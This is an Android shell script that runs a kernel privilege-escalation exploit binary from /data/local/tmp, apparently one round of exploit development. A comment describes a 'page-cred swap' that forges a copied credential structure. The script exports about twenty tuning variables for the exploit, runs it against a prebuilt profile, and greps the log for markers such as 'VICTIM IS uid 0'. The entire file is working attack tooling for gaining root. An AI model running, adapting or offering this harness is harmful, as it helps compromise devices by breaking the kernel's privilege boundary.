#!/system/bin/sh
# Round 101: page-cred swap with the cred copy now filled (usage/caps/security/
# user_ns/group_info from the profile) and gid forced to 2000.
BIN=/data/local/tmp/glkMQ
LOG=/data/local/tmp/l5_r104.log
export GLK_L5=1
export GLK_HKIP_UNSHARE=1
export GLK_FAKE_GID=2000
export GLK_CRED_PAGE_OFF=1080
export GLK_SIGKICK=1
export GLK_SIGGUARD=1
export GLK_NO_PUNCH=1
export GLK_SHIFT=${SHIFT:-4}
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
{
echo "=== round101 verdicts (shift=$GLK_SHIFT) ==="
grep -a "cred copy" $LOG | tail -2
grep -a "L5 unshare:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG
grep -a "victim U:" $LOG | tail -1
} >> /data/local/tmp/verdicts.txt 2>&1